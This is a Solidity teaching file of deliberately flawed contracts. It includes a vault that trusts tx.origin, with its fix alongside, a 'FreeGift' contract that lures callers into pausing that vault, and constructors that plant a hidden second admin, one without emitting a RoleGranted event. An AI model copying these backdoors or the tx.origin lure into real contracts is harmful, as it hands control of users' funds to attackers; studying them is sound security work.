// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Ownable} from "@openzeppelin/contracts/access/Ownable.sol";
import {AccessControl} from "@openzeppelin/contracts/access/AccessControl.sol";
import {TransparentUpgradeableProxy} from "@openzeppelin/contracts/proxy/transparent/TransparentUpgradeableProxy.sol";

/// Teaching examples only. Never deploy. `extra` plants a second admin.
contract Vault is Ownable, AccessControl {
    constructor(address admin, address extra) Ownable(admin) {
        _grantRole(DEFAULT_ADMIN_ROLE, admin);
        if (extra != address(0)) _grantRole(DEFAULT_ADMIN_ROLE, extra);
    }
}

contract Proxy is TransparentUpgradeableProxy {
    constructor(address logic, address admin) TransparentUpgradeableProxy(logic, admin, "") {}
}

contract LogicV1 { uint256 public value; }
contract LogicV2 { uint256 public value; function set(uint256 v) external { value = v; } }

/// Proof 1: trusts whoever started the transaction.
contract OriginVault {
    address public owner;
    bool public paused;
    constructor(address o) { owner = o; }
    function pause() external virtual { require(msg.sender == owner || tx.origin == owner); paused = true; }
}

/// The fix: trusts only the direct caller.
contract SenderVault {
    address public owner;
    bool public paused;
    constructor(address o) { owner = o; }
    function pause() external { require(msg.sender == owner); paused = true; }
}

interface IPausable { function pause() external; }

/// Looks harmless to the person who calls claim().
contract FreeGift {
    IPausable immutable target;
    constructor(address t) { target = IPausable(t); }
    function claim() external { target.pause(); }
}

/// Proof 2: the second admin is set without a RoleGranted event.
contract SilentAdmin {
    mapping(bytes32 => mapping(address => bool)) public hasRole;
    event RoleGranted(bytes32 indexed role, address indexed account, address indexed sender);
    constructor(address listed, address silent) {
        hasRole[bytes32(0)][listed] = true;
        emit RoleGranted(bytes32(0), listed, msg.sender);
        hasRole[bytes32(0)][silent] = true;
    }
}
